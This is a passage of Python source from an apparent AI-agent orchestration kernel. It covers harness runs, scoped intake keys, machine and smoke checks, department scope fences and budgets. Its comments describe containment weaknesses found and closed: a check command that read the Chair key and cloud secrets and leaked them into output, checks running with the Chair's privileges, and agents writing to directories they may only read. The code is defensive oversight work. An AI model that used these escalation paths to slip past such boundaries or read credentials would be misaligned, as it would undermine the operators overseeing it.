            _, evidence = failure.classify_log(r["log_path"])
            return f"\nMeasured cause: {recorded}" + (f" — {evidence}" if evidence else "") + "."
        try:
            tail = Path(r[0]).read_text(errors="replace")[-6000:] if r else ""
        except OSError:
            tail = ""
        a = self._ask("triage", f"Log of a failed agent run:\n{tail}", {"cause": choice(
            "What most likely made this run fail?", FAILURE_CAUSES)}) if tail else None
        if a is None:
            return ""
        cause, conf = picked(a["cause"])
        return f"\nLikely cause (decision model, {conf:.0%}): {cause}: {FAILURE_CAUSES.get(cause, '')}."

    # ── push mode ─────────────────────────────────────────────────────────
    def run_driver(self, claimed: Claimed, driver_name: str) -> dict:
        drv = drivers.get(self.home, driver_name)
        brief = briefs.load(self.home, claimed.run["id"])
        workdir = claimed.node.get("workdir")
        trusted = drv.read_only_enforced and self.config["planner"].get("trust_harness_read_only")
        guard = (vocab.POSTURE[claimed.run["kind"]] == "observe" and workdir and Path(workdir).is_dir()
                 and self.config["planner"]["enforce_read_only"] and not trusted
                 and not claimed.brief_dir.resolve().is_relative_to(Path(workdir).resolve()))
        ignore = list(self.config["planner"].get("guard_ignore") or [])
        before = staleness.snapshot(Path(workdir), ignore) if guard else None

        def alive() -> bool:  # the harness is still working: keep its lease (a dead dispatcher stops renewing)
            try:
                self.work.heartbeat(claimed.run["id"])
                return True
            except TransitionError:  # the agent already submitted, or the run was swept: stop the harness
                return False
        out = drivers.run(self.home, drv, brief, claimed.token, alive=alive, isolation=self.isolation)
        if out.get("usage"):
            self.work.set_run_usage(claimed.run["id"], **out["usage"])
        changed = staleness.changes(before, staleness.snapshot(Path(workdir), ignore)) if guard else []
        breach = (f"{claimed.run['kind']} run modified the working directory (must be read-only): "
                  + ", ".join(changed[:5]) + (f" and {len(changed) - 5} more" if len(changed) > 5 else ""))
        if self.work.get_run(claimed.run["id"])["status"] != "running":  # the agent submitted itself (pull-in-push)
            if changed:  # too late to discard the result: record it where audits and retros see it
                with write_txn(self.wconn):
                    self.work._event("task", claimed.node["id"], None, None, f"read-only breach: {breach}",
                                     actor=f"emp:{claimed.employee['id']}" if claimed.employee else None)
            post = self.post_execute(claimed.node["parent_id"]) if claimed.run["kind"] == "execute" else {}
            return {"stage": claimed.run["kind"], "submitted_by_agent": True, "breach": [breach] if changed else None,
                    **post, "work": self.work.work_of(claimed.node["id"])}
        if changed:
            return self._contract_breach(self.work.get_run(claimed.run["id"]), [breach], out, out["exit_code"])
        if out.get("envelope") is None:
            # The body produced no envelope. A harness that printed its answer but never wrote the
            # file — the observed failure is a body that reasons its way to `holon_submit` and then
            # keeps exploring until the timeout takes it — leaves the run with nothing at all, so
            # the stage is recycled with no record of what it tried. Record the stall: a kernel
            # event says so, surfaced to the Chair, and a guard test below keeps it from regressing.
            self.work._event("run", claimed.run["id"], None, None,
                            "no envelope: the body produced no result (kept exploring until its "
                            "budget ran out); its output is in driver.log",
                            actor=f"emp:{claimed.employee['id']}" if claimed.employee else None)
        return self.submit(claimed.run["id"], out["envelope"], out["exit_code"], driver_output=out)

    def export_department(self, dept: str, dest: str) -> dict:
        """G12: write one department's archive (see execution/portability.py)."""
        from holon.execution import portability
        d = self.org.dept(dept)
        return portability.export_department(self, d["id"], dest)

    def import_department(self, archive: str) -> dict:
        """G12: create a department from an archive (see execution/portability.py)."""
        from holon.execution import portability
        return portability.import_department(self, archive)

    def intake_file(self, key: str, title: str, intent: str, *, dept: str | None = None,
                    task_class: str | None = None, risk: str = "normal",
                    acceptance: str | None = None, priority: int = 3) -> dict:
        """File work with an **intake key** — G4, the Chair-key-free external intake.

        A scanner in a venture pool has no Holon identity, so before this every lead it
        found stopped at the Chair. This is the credential that ends that stop, and it is
        scoped three ways so it is never a second Chair key:

        1. **One department.** The key names its own; filing anywhere else is refused,
           and the refusal names the department it tried.
        2. **A grade floor the Chair sets per department.** A key at G1 cannot file an
           irreversible job (G4) or anything the floor puts above it.
        3. **The task classes the key may file**, so a key for `lead` does not file
           `objective`.

        The filed work is a normal root node: it enters the work graph, is planned,
        approved, executed and verified like anything else. The key only *files*; it
        never approves and never decides.
        """
        p = self.auth.intake_principal(key)
        target = dept or p.dept_id
        if not target:
            raise PermissionError("an intake key must name the department it files into")
        if target != p.dept_id:
            raise PermissionError(f"an intake key for {p.dept_id} cannot file into {target}")
        if p.task_classes and task_class and task_class not in p.task_classes:
            raise PermissionError(f"an intake key for {p.dept_id} may not file task class "
                                   f"{task_class!r} (it may file: {', '.join(p.task_classes)})")
        # the floor: the Chair's per-department limit, and the risk's own floor
        risk_floor = grading.RISK_FLOOR.get(risk, 1)
        limit = grading.parse_grade(p.floor) if isinstance(p.floor, str) else 1
        if risk_floor > limit:
            raise PermissionError(f"an intake key for {p.dept_id} has floor {p.floor}; "
                                   f"this job is {risk} (floor G{risk_floor})")
        d = self.org.dept(target)
        work = self.work.add_work(title, intent, dept=d["id"], task_class=task_class, risk=risk,
                                   acceptance=acceptance, priority=priority, source="intake",
                                   requested_by=p.actor, expand=True)
        return work

    # ── machine checks: acceptance a command can decide, run by the kernel, not by an agent ──
    def checks_for(self, work: dict) -> list[str]:
        """The commands this work must pass, as a plain list (the order they run in)."""
        return [c for c, _ in self.check_specs(work)]

    def check_specs(self, work: dict) -> list[tuple[str, float]]:
        """(command, timeout) pairs, each carrying the budget DECLARED for it.

        The declarations exist and were read by nothing. The live instance sets
        `timeout = 120` on all four `[checks.class.<name>]` entries, while `run_checks` passed
        `checks.timeout_s` -- 600 -- for every command regardless of where it came from. So a
        class that declares a tight budget ran with the loose one, and the declared value was
        decoration: measured 2026-11-16, `run_checks` read `self.config["checks"]["timeout_s"]`
        and never consulted `class.<name>.timeout` or `dept.<slug>.timeout`.

        The three sources keep their own budgets, and the global is the default for a command
        whose section names none. A class budget is the tightest thing the operator declared
        about that class, so it applies to that class's commands and not to the global ones.
        """
        c = self.config.get("checks", {})
        default = float(c.get("timeout_s") or 0)
        slug = self._dept_slug(work.get("dept_id"))
        klass = (c.get("class") or {}).get(work.get("task_class") or "", {})
        dept = (c.get("dept") or {}).get(slug, {}) if slug else {}

        def budget(section: dict) -> float:
            t = section.get("timeout")
            return float(t) if t else default

        return ([(cmd, default) for cmd in c.get("commands", [])]
                + [(cmd, budget(dept)) for cmd in dept.get("commands", [])]
                + [(cmd, budget(klass)) for cmd in klass.get("commands", [])])

    def _check_env(self) -> dict:
        """The kernel's environment for a command it runs itself: an ALLOWLIST, not a denylist.

        It used to be the whole environment minus three credential names. Measured 2026-11-12 on
        a script-lane command: the command saw HOLON_CHAIR_KEY_FILE, AWS_SECRET_ACCESS_KEY and a
        provider API key, read the Chair key out of the first, read work.db and memory.db, and a
        fragment of the Chair key landed IN THE WORK'S OWN OUTPUT — which the heartbeat writes
        into the database and into a report nobody reads. The script lane runs unattended, so the
        token-less lane was the most privileged path in the kernel: it carried more than any body
        gets. A body gets an allowlist (`kernel_env`); a command the kernel runs gets the same one.
        """
        return {**kernel_env(self.home), "HOLON_HOME": str(self.home.root)}

    def run_checks(self, work: dict) -> list[dict]:
        """Run the work's checks in its workdir. Every result is posted on the work (the verifier reads it
        in its context) and logged as an event; the caller turns a failure into rework."""
        # N-4 (Hydrogen IG-2): A MACHINE CHECK RUNS IN AN AGENT-AUTHORED WORKDIR. `_exec` already
        # routes it through the isolation runner when a boundary exists, but its fallback runs the
        # command as a plain subprocess of the KERNEL process -- i.e. as the Chair user. On the
        # fresh-install default (isolation absent) that is an AI-influenced process executing with the
        # Chair's privileges, the exact escalation the trust boundary exists to prevent. Refuse rather
        # than silently degrade: an operator who genuinely wants unisolated checks (a scratch home, a
        # test fixture) says so with `[allow_unisolated_exec]`, and the default is to stop. The
        # posture is also named by `doctor` (isolation.runner / a dedicated finding), so a silent
        # fallback cannot be the thing that ships.
        checks_cfg = self.config.get("checks") or {}
        sandbox_mode = str(checks_cfg.get("sandbox") or "none").lower()
        sandbox_image = str(checks_cfg.get("sandbox_image") or "python:3.12-slim")
        oci_isolated = sandbox_mode in ("docker", "podman")
        if not self.isolation and not oci_isolated and not (self.config.get("healing") or {}).get("allow_unisolated_exec"):
            raise PermissionError(
                "machine checks would run as the Chair user: the isolation boundary is absent, so a "
                "`[checks]` command in an agent-authored workdir executes with the kernel's own "
                "privileges. Stand the boundary up (`holon isolation apply`), enable `[checks] sandbox`, or set "
                "`[healing] allow_unisolated_exec = true` in holon.toml to run unisolated "
                "deliberately (a scratch instance or a test).")
        cmds = self.check_specs(work)
        workdir = self._run_workdir(None, work)
        if not cmds or not workdir or not Path(workdir).is_dir():
            return []
        cache_reusable = bool(checks_cfg.get("cache_reusable"))
        fp = None
        rel_scope: list[str] = []
        rules_digest = ""
        if cache_reusable:
            import hashlib
            plan = self.work.approved_plan(work["id"])
            writes = ((plan or {}).get("output") or {}).get("body", {}).get("writes") or []
            rel_scope = [w for w in writes if isinstance(w, str) and w and "://" not in w]
            if rel_scope:
                rules_digest = hashlib.sha256(
                    json.dumps([(c, int(t)) for c, t in cmds], sort_keys=True).encode()
                ).hexdigest()
                instruction = f"{work.get('title') or ''}\n{work.get('intent') or ''}\n{work.get('acceptance') or ''}"
                try:
                    fp = staleness.compute_validation_fingerprint(
                        Path(workdir), rel_scope, rules_digest=rules_digest, instruction=instruction
                    )["fingerprint"]
                    hit = self.validation_cache.lookup(fp)
                    if hit and hit["results"] and all(r.get("ok") for r in hit["results"]):
                        reused = [{**r, "reused": True} for r in hit["results"]]
                        summary = ", ".join(f"`{r['command']}` ok [cached]" for r in reused)
                        with write_txn(self.wconn):
                            self.work._event("task", work["id"], None, None, f"checks: {summary}", actor="kernel")
                        return reused
                except ValueError:
                    fp = None
        results = []
        for cmd, timeout in cmds:
            if oci_isolated and not self.isolation:
                from holon.execution import sandbox as _sandbox
                code, out, err = _sandbox.run_isolated(
                    ["sh", "-lc", cmd],
                    workdir,
                    runtime=sandbox_mode,
                    image=sandbox_image,
                    env={**self._check_env(), "HOLON_WORK_ID": work["id"]},
                    timeout_s=int(timeout),
                )
                tail = out + err
            else:
                code, tail = self._exec(cmd, workdir, {"HOLON_WORK_ID": work["id"]}, int(timeout))
            tail = tail[-1500:]
            results.append({"command": cmd, "exit_code": code, "ok": code == 0, "tail": tail.strip()})
        if cache_reusable and fp and rel_scope and results and all(r.get("ok") for r in results):
            self.validation_cache.record(
                fp, work_id=work["id"], scope=rel_scope, results=results, rules_digest=rules_digest
            )
        summary = ", ".join(f"`{r['command']}` {'ok' if r['ok'] else 'FAILED (' + str(r['exit_code']) + ')'}"
                            for r in results)
        dept = self._dept_slug(work.get("dept_id"))
        with write_txn(self.wconn):
            self.work._event("task", work["id"], None, None, f"checks: {summary}", actor="kernel")
            self.work._message("kernel", "Machine checks after execution: " + summary + "".join(
                f"\n\n`{r['command']}` (exit {r['exit_code']}):\n```\n{r['tail'][-600:]}\n```" for r in results),
                f"dept:{dept}" if dept else "org", kind="channel", task_id=work["id"])
        return results

    # ── scope: what a department's employees may reach beyond their work's workdir ──
    def scope(self, dept_slug: str | None) -> dict:
        """The effective reach for a department: [scope] plus [scope.dept.<slug>], plus what every
        pooled unit grants (U2). A pooled unit's roots join `read_roots` — presence and reads, never
        the pen (BYLAWS §14) — and, when the department already has a terminal fence (`commands` or
        `act_commands`, whichever exists), its services' entry-point binaries join that fence. `name` is the slug when the department has its own
        section, else "org"; harness adapters build one sandbox per name."""
        base = self.config.get("scope", {})
        own = (base.get("dept") or {}).get(dept_slug) if dept_slug else None
        merged = {k: [*base.get(k, []), *((own or {}).get(k, []))] for k in ("roots", "commands", "act_commands")}
        pooled = units.pooled_by(self.wconn, dept_slug) if dept_slug else []
        merged["read_roots"] = [r for u in pooled for r in u["roots"]]
        binaries = [s["command"].split()[0] for u in pooled for s in u["services"] if s.get("command")]
        for key in ("commands", "act_commands"):
            # only a fence that exists: an empty list means ungoverned, and deriving one out of
            # pooling would refuse every other command the department runs (R-05) — and the act
            # fence is a fence too, so an act_commands-only department gets the binaries (red-team)
            if merged[key]:
                merged[key] = list(dict.fromkeys(merged[key] + binaries))
        merged["roots"] = [str(Path(r).expanduser()) for r in merged["roots"]]
        merged["read_roots"] = [str(Path(r).expanduser()) for r in merged["read_roots"]]
        return {"name": dept_slug if own is not None else "org", **merged}

    def scopes(self) -> list[dict]:
        """Every distinct scope: "org" first, then one per department with a [scope.dept.<slug>] section."""
        return [self.scope(None)] + [self.scope(s) for s in sorted((self.config.get("scope", {}).get("dept") or {}))]

    def scope_fingerprint(self) -> str:
        import hashlib
        return hashlib.sha256(json.dumps(self.scopes(), sort_keys=True).encode()).hexdigest()[:12]

    # ── a department's entry points: what it runs, declared in one place ──
    #
    # `scope()` answers "what may this department touch". This answers the other half --
    # "what does it run" -- which nothing answered. The two together are the department:
    # reach plus surface. Declaring them is what lets `holon dept` list a department's
    # commands instead of an agent guessing a filename, and what lets lint fail when a
    # script appears that nobody declared.
    def dept_entrypoints(self, dept_slug: str | None = None) -> list[dict]:
        """Every declared entry point: {dept, name, help, command, argv, path, exists}.

        `command` is a string split with `shlex` (never a shell), so a declaration
        cannot smuggle a pipeline or a redirect. `path` is the first argv token resolved
        against the department's roots, and `exists` is the lint's handle: a declaration
        naming a missing file is a declared surface that cannot run.
        """
        import shlex
        declared = self.config.get("dept") or {}
        slugs = [dept_slug] if dept_slug else sorted(declared)
        out: list[dict] = []
        for slug in slugs:
            block = declared.get(slug)
            if not isinstance(block, dict):
                continue
            entries = block.get("entrypoints") or []
            if not isinstance(entries, list):
                continue
            for raw in entries:
                if not isinstance(raw, dict):
                    continue
                name = str(raw.get("name") or "").strip()
                command = str(raw.get("command") or "").strip()
                if not name or not command:
                    continue
                # A declaration may carry the argv its script REQUIRES. Measured
                # 2026-11-16: 8 of the 17 live declarations died on invocation -- 7 at the
                # script's own argparse (a required --domain/--url the declaration never
                # supplied) and 1 on empty stdin. A declared address that cannot be run as
                # declared is worse than no address, because the listing says it works.
                raw_args = raw.get("args") or []
                default_args = [str(a) for a in raw_args] if isinstance(raw_args, list) else []
                try:
                    argv = shlex.split(command)
                except ValueError:
                    argv = command.split()
                head = argv[0] if argv else ""
                # Resolve a relative declaration to the path it names.
                #
                # Measured twice on 2026-11-16, because both obvious rules are wrong:
                #  * taking the first scope root where the file EXISTS and falling back to
                #    the instance root otherwise made a MISSING script resolve to a
                #    different path than the error names, and the `dept run` fence then
                #    measured one tree while execution used another;
                #  * taking the first root unconditionally broke every live declaration,
                #    because the instance spells them instance-relative
                #    (`departments/<slug>/scripts/x.py`) and the root is already
                #    `<home>/departments/<slug>`, so joining produced a DOUBLED root and
                #    every entry point reported missing.
                # So: try the instance root first (the spelling the instance uses), then
                # each department root (the spelling a department-relative declaration
                # uses), and take the first candidate that exists. A declaration naming
                # nothing that exists resolves to the instance-root candidate, so the
                # error reports the path an operator would expect to create.
                # WHICH TOKEN IS THE SCRIPT. An interpreter prefix is legitimate
                # (`/usr/bin/python3 scripts/build.py`), and taking argv[0] made the
                # INTERPRETER the entry point: the declaration passed the existence check
                # while the script it names was missing, and the scope fence measured
                # /usr/bin/python3 rather than the department's file. Measured
                # 2026-11-16: `/usr/bin/python3 scripts/nope.py` with no such file
                # reported exists=True and lint was silent.
                tokens = [tok for tok in argv if tok]
                script_tok = next(
                    (tok for tok in tokens if tok.endswith((".py", ".sh"))),
                    head)
                path = Path(script_tok).expanduser() if script_tok else None
                if path is not None and not path.is_absolute():
                    roots = [Path(r) for r in self.scope(slug).get("roots") or []]
                    candidates = [self.home.root / path, *[r / path for r in roots]]
                    path = next((c for c in candidates if c.exists()), candidates[0])
                out.append({
                    "dept": slug,
                    "name": name,
                    "help": str(raw.get("help") or ""),
                    "command": command,
                    "argv": argv,
                    "args": default_args,
                    "path": str(path) if path else "",
                    # is_file(), not exists(): a directory named `scripts` satisfied
                    # exists() and read as a declared, runnable entry point.
                    "exists": bool(path and path.is_file()),
                })
        return out

    def dept_entrypoint(self, dept_slug: str, name: str) -> dict:
        """One declared entry point, or LookupError naming what does exist."""
        found = [e for e in self.dept_entrypoints(dept_slug) if e["name"] == name]
        if not found:
            have = ", ".join(e["name"] for e in self.dept_entrypoints(dept_slug)) or "none"
            raise LookupError(f"no entry point {name!r} in {dept_slug}; declared: {have}")
        return found[0]

    # ── smoke: the infrastructure a department runs on, checked before its agents run ──
    def smoke_checks(self, dept: str | None = None) -> list[dict]:
        """Every declared smoke check, including a `retired` flag when the operator declares the
        check's subject gone: {dept, name, cmd, critical, timeout, reason, retired, retired_reason}.
        The runner honours it (it reports rather than executes), and `holon smoke` prints it."""
        sm = self.config.get("smoke", {})
        found: list[tuple] = [(None, c) for c in sm.get("checks") or []]
        # A unit's own declared `health` probe is a smoke check, named `<unit>:<service>`.
        # Two consumers were already built for that name and nothing wrote it (red-team, 2026-10-24):
        # `integrity/doctor`'s C3 warning looks up `failed.get(f"{slug}:{service}")`, and
        # `capabilities/context` marks a route `(down)` from that same name. Both read a key the
        # producer never emitted, so a unit declaring `health = "kosmos --version"` was an
        # operator told their probe was being watched while no duty ever ran it -- the whole C3
        # fix was a consumer with no producer, the same failure mode as Fix 4's.
        # Derived, not declared: an operator adds a capability and the probe appears, and it
        # cannot go stale, because the manifest it comes from is the thing being checked.
        # Scoped so a unit nobody pools contributes no noise, but the default org-wide sweep
        # covers EVERY pooled unit. When a department IS named, the sweep narrows to what that
        # department pools, which is the set a failing probe is actually relevant to.
        pooled: list[str] = [r["slug"] for r in self.wconn.execute(
            "SELECT DISTINCT u.slug FROM unit_edges e JOIN units u ON u.slug = e.slug"
            " WHERE e.kind='pool'").fetchall()]
        if dept:
            pooled = [r["slug"] for r in self.wconn.execute(
                "SELECT DISTINCT u.slug FROM unit_edges e JOIN units u ON u.slug = e.slug"
                " WHERE e.kind='pool' AND (e.other=? OR e.other='*')", (dept,)).fetchall()]
        try:
            for slug in pooled:
                for s in self.wconn.execute("SELECT service, health FROM unit_services"
                                            " WHERE slug=? AND trim(coalesce(health, '')) <> ''",
                                            (slug,)).fetchall():
                    found.append((dept, {"name": f"{slug}:{s['service']}", "cmd": s["health"],
                                      "critical": False,
                                      "reason": f"{slug}'s declared probe for its"
                                                f" `{s['service']}` route"}))
        except Exception:
            pass  # a smoke report must never be blocked by a probe the kernel failed to read
        for slug, sub in (sm.get("dept") or {}).items():
            if dept and slug != dept:
                continue
            found += [(slug, c) for c in sub.get("checks") or []]
            if sub.get("file"):
                f = Path(sub["file"]).expanduser()
                try:
                    found += [(slug, c) for c in tomllib.loads(f.read_text()).get("checks") or []]
                except (OSError, tomllib.TOMLDecodeError) as e:
                    found.append((slug, {"name": f"smoke file {f}", "cmd": f"echo {shlex.quote(str(e))}; false",
                                         "critical": True, "reason": "the department's smoke manifest must load"}))
        # A check's own provenance: the department declares its reach, and a check whose command
        # names nothing inside it is a check about somewhere else. Measured 2026-11-04 on the live
        # instance closing G14: 12 of `career-pipeline`'s 20 checks run scripts that live in the
        # operator's other stack, and six of them fail. A stack-B path defect became
        # `smoke.critical` on A's doctor, and the incident it opened has sat open since
        # 2026-10-30 -- five days of the Chair's board carrying an error that is nobody's work
        # on this side. The two stacks are separate programs (AGENTS.md law 10) and law 2 keeps a
        # harness name out of here, so this never names a system: it asks the department what it
        # owns and reports a check that lives outside it.
        #
        # Derived, not declared, on the same agnostic signal as `reach()`: a department's own
        # scope roots. An unparsable command yields no paths and therefore reads as outside,
        # which is the safe direction -- a command nobody can parse is not one we can excuse, and
        # the finding stays visible as a warning rather than being silenced as a pass.
        return [{"dept": d, "name": c.get("name") or c.get("cmd", "?"), "cmd": c.get("cmd", "false"),
                 "critical": bool(c.get("critical")), "timeout": int(c.get("timeout") or sm.get("timeout_s") or 60),
                 "reason": c.get("reason", ""),
                 # `retired` survives the projection: the runner reads it above, and a field the
                 # projection drops is a field the runner never sees, so the arm is dead code.
                 "retired": bool(c.get("retired")),
                 "retired_reason": c.get("retired_reason") or c.get("reason", ""),
                 "elsewhere": self._check_elsewhere(d, c.get("cmd", ""))} for d, c in found]

    def _check_elsewhere(self, dept: str | None, cmd: str) -> bool:
        """True when the command names paths and NONE of them is inside the department's reach.

        A command naming no path at all is not elsewhere: it is a probe of a service or a binary
        on PATH (`genome doctor`, `curl http://127.0.0.1:20128/v1/models`), and calling that
        "somewhere else" would silence the only checks that watch a department's runtime.
        Measured 2026-11-04 on the live instance closing G14: the first draft answered "outside"
        for a command with no path, so the real A-side failure in the guard's own fixture was
        downgraded to a warning -- this rule over-reaching in exactly the direction it exists to
        prevent. So the shape is: paths were named, and every one of them is somewhere else.

        Derived, not declared, on the same agnostic signal as `reach()`: the department's own
        scope roots. Nothing here names a system or a stack (law 2 and law 10: this derivation
        never says what "somewhere else" is, only that it is not what this department declared).
        """
        roots = [Path(r).expanduser() for r in (self.scope(dept).get("roots") or []) if r]
        if not roots:
            return False   # a department declaring no reach owns nothing to be outside of
        # Scan the command as text, not as tokens: a path hidden inside a quoted script body is
        # still a path. Measured 2026-11-04 against the live corpus: `career-pipeline`'s
        # `apply-job-ashby-import` runs `python3 -c "... expanduser('~/organism/.../apply_job.py')"
        # and `shlex.split` hands the whole body back as ONE token beginning with `import`, so a
        # token scan saw only `/usr/bin/python3` and graded the department's own failing script as
        # "somewhere else". Tokens also lose a quoted path containing a space.
        #
        # Env-var prefixes are expanded before the scan, because the live corpus spells paths that
        # way: measured 2026-11-04, four of `career-pipeline`'s checks name their tree only as
        # `$HOME/<...>`, and a regex that only recognises `/` and `~/` finds NO path in them at
        # all -- so a failing one reads as "a probe, not elsewhere" and stays an A-side critical
        # error. `$HOME` is the only variable the corpus uses, so the expansion is a one-name
        # map; an unknown variable is deliberately NOT substituted, because guessing could move a
        # path we cannot see. (A variable the shell would resolve to a different tree than we do
        # is a case for the command to name the path outright.)
        cmd = cmd or ""
        for name in ("$HOME", "${HOME}"):
            if name in cmd:
                cmd = cmd.replace(name, str(Path.home()))
        raw_paths = re.findall(r"(?:^|[\s'\"=(:;])((?:/|~/)[\w@.+~-]+(?:/[\w@.+~-]+)*/?)", cmd)
        saw_path = False
        for raw in raw_paths:
            try:
                p = Path(raw).expanduser()
            except (RuntimeError, OSError):
                continue   # an unexpandable token is not a path
            saw_path = True
            if any(p == r or r in p.parents for r in roots):
                return False
        return saw_path

    def run_smoke(self, dept: str | None = None) -> list[dict]:
        """Run the smoke checks (as the agent user under isolation: they exercise what agents use), in the
        department's first scope root (else the instance), and remember the results for the gate."""
        results = []
        for c in self.smoke_checks(dept):
            # A RETIRED CHECK IS NOT A FAILING CHECK, AND IT USED TO BE ONE. Twelve blocks in the
            # live estate's own `holon.toml` declare themselves RETIRED or Demoted in their reason
            # field -- "the organism genome contract governs organism pools; this department now
            # lives in the Holon instance" -- and the runner had no concept of that state, so each
            # one still EXECUTED, still failed on paths that no longer exist, and still opened a
            # breaker. MEASURED 2026-11-26: 6 of the 10 failing checks are retired or superseded,
            # and they hold **3,570 refusals** of real ready work. A check whose subject is gone is
            # a row to delete, and until it is deleted it must REPORT as retired rather than
            # execute against a deleted path -- the operator can then see "6 retired" instead of
            # "6 failing" and tell a live fault from a dead check.
            if c.get("retired"):
                results.append({**c, "ok": None, "retired": True, "exit_code": None,
                                "tail": c.get("retired_reason") or c.get("reason") or "",
                                "seconds": 0.0})
                continue
            # writable scope roots only: a department whose only reach is pooled has no root it may
            # write smoke artifacts into, so its checks run in the instance root (the explicit
            # decision R-06 asks for — a pooled root is read-only, never a smoke cwd)
            roots = self.scope(c["dept"])["roots"] if c["dept"] else []
            cwd = next((r for r in roots if Path(r).is_dir()), str(self.home.root))
            started = datetime.now(timezone.utc)
            code, out = self._exec(c["cmd"], cwd, {}, c["timeout"])
            results.append({**c, "ok": code == 0, "exit_code": code, "tail": out.strip()[-600:],
                            "seconds": round((datetime.now(timezone.utc) - started).total_seconds(), 2)})
        if not dept:
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR REPLACE INTO settings VALUES ('smoke', ?)",
                                   (json.dumps({"ts": now(), "results": results}),))
        return results

    def smoke_results(self, max_age_min: float | None = None) -> list[dict]:
        """The last smoke results; re-run when older than `max_age_min` (default [smoke] every_min)."""
        raw = self._setting("smoke")
        ts, rows = _smoke_payload(raw)
        age = float(self.config["smoke"]["every_min"] if max_age_min is None else max_age_min)
        fresh = ts and ts > (datetime.now(timezone.utc) - timedelta(minutes=age)).strftime(
            "%Y-%m-%dT%H:%M:%S.%fZ")
        if fresh:
            return rows
        # Read-only mode: the cache is stale or absent and re-running would write it. Running the
        # checks is not the doctor's job when it cannot record them, and a probe that leaves state
        # behind is exactly what `--mode ro` promises not to be (2026-10-30: `holon --home …
        # --mode ro doctor` died at this INSERT on a live instance, so the read-only door closed
        # off the one instrument that says whether the boundary is on). Serve the stale cache --
        # the findings are then labelled, not invented -- and report the staleness to the caller.
        if self.readonly:
            return rows
        return self.run_smoke() if self.smoke_checks() else []

    def smoke_verdict_ts(self) -> str | None:
        """When the smoke results being served were measured, as the cache records it.

        `smoke_results()` either re-runs the checks -- so its answer is as of now -- or serves the
        cache, so its answer is as of `ts`. It returned only the rows, and the one fact that tells
        those two apart was read to decide between them and then dropped. The read-only door is
        where that matters: it serves a stale cache on purpose, and `doctor` is the instrument an
        agent trusts to say how old its own answer is. A caller that cannot date a verdict cannot
        tell a live one from a two-day-old one, and both read as "the live state".
        """
        raw = self._setting("smoke")
        # A timestamp is returned only when it is a STRING: this method's answer is interpolated
        # into the doctor's message, so a numeric `ts` used to reach the operator as
        # "measured at 12345". Same reader as the other two -- see `_smoke_payload`.
        ts, _ = _smoke_payload(raw)
        return ts

    def smoke_blocked(self) -> list[str]:
        """Departments whose agents wait: a critical check of theirs, or one for everyone, failed last time.
        The incident department is never blocked, so it can fix what broke. Uses the cache only: the gate
        never runs commands inside a claim."""
        raw = self._setting("smoke")
        # One reader for the whole family (see `_smoke_payload`): a cache whose `results` is an
        # object rather than a list blocks nobody, rather than raising inside the claim gate.
        # This is the reader an agent's claim goes through, which is why it cannot be the one
        # that assumes the most.
        _, rows = _smoke_payload(raw)
        # A RETIRED CHECK BLOCKS NOBODY. `run_smoke` marks one `ok=None, retired=True`, and this
        # line tested `not r.get("ok")` -- so a check the operator had marked gone was read as a
        # failing critical check, and THIS gate, the one an agent's claim goes through, refused
        # the work. That is the same defect `cli.py`'s printer reproduced until `4904c03` and
        # `doctor.py` reproduced until `873d5af`: the value's truthiness read as the item's state.
        failed = [r for r in rows if r.get("critical") and not r.get("retired")
                  and r.get("ok") is False]
        if not failed:
            return []
        everyone = any(r.get("dept") is None for r in failed)
        slugs = {r.get("dept") for r in failed if r.get("dept")}
        spare = self.config["healing"]["incident_dept"]
        return [d["id"] for d in self.org.depts() if d["slug"] != spare and (everyone or d["slug"] in slugs)]

    # ── budgets: how much work a department may have in flight, and start per day ──
    def budget(self, dept_slug: str | None) -> dict:
        b = {k: v for k, v in self.config.get("budget", {}).items() if k != "dept"}
        if dept_slug:
            for k, v in self.config.get("budget", {}).get("dept", {}).get(dept_slug, {}).items():
                # A CEILING may only be TIGHTENED by a department override. The merge was
                # `dict.update`, so the department's value replaced the organization's, and
                # "last write wins" meant the LAST of the two decided -- the department's. A
                # per-target override that can only ever loosen a shared bound is not an override,
                # it is an escape: the organization sets `[budget] max_running_per_dept = 2` to
                # bound total load across the estate and one department declares 5, so the estate
                # read 5. `min` makes the direction one-way, and `0` needs no special case -- it is
                # the smallest value a ceiling can hold and is already what "no cap" means, so
                # `min(2, 0)` is 0 and the documented escape survives.
                # A SWITCH (`unlimited`, `results_cap_blocks`) is not a ceiling and is replaced
                # outright. `bool` is a SUBCLASS of `int`, so `isinstance(v, bool)` has to be
                # checked explicitly or `min(True, False)` would decide the estate's switches.
                b[k] = v if isinstance(v, bool) or k not in b or isinstance(b[k], bool) \
                    else min(b[k], v)
        _float_keys = {"cost_per_run", "max_usd_per_dept_per_day", "reservation_usd_per_run"}
        return {k: (float(v) if k in _float_keys else int(v)) for k, v in b.items()}

    def budget_usage(self, dept_id: str) -> dict:
        """How much of a department's day is spent: what it STARTED, and what it PRODUCED.

        Two numbers, because they answer two different questions and the answer to one is not
        the answer to the other. Measured live 2026-11-12, last 24 hours:

            tools            8 started,  1 produced a result
            executive        8 started,  2 produced a result
            oss-growth       5 started,  0 produced a result
            career-pipeline  5 started,  5 produced a result
            freelance-agency 2 started,  2 produced a result

        `oss-growth` had 4 crashes and a timeout and produced NOTHING, and its seven scheduled
        operations could not start: the failures had spent the allowance the operations needed.
        The budget is of WORK, so it counts work delivered; the runaway bound is a separate
        ceiling over attempts (see `over_budget`).
        """
        since = (datetime.now(timezone.utc) - timedelta(days=1)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        # NO JOIN, and EVERY COUNT IS INSIDE THE WINDOW.
        #
        # Two mistakes were made here and the doctor caught both, which is the thing this whole
        # series is about. First: a LEFT JOIN on `outputs` MULTIPLIES the run rows, so every
        # count taken over them inflates with the number of outputs per run. Second, and worse:
        # the results count had no date filter at all, so it counted every result the department
        # had EVER produced -- it reported "22 of 12 results delivered" for a department that
        # had delivered 2 in the day. `EXISTS` asks the question per run and answers once, and
        # the window is stated on every count, so the number means what the name says.
        running, today, results = self.wconn.execute(
            "SELECT sum(r.status='running'), sum(r.started_at>?), "
            "sum(CASE WHEN r.started_at>? AND EXISTS (SELECT 1 FROM outputs o WHERE o.run_id=r.id) "
            "THEN 1 ELSE 0 END) "
            "FROM runs r JOIN tasks t ON t.id=r.task_id "
            "WHERE t.dept_id=?", (since, since, dept_id)).fetchone()
        return {"running": running or 0, "runs_last_24h": today or 0, "results_last_24h": results or 0}

    def _claimable_for(self, employee_id: str, stage: str | None, backed: set) -> bool:
        """Does this body have a READY task in its stage that is not backing off?

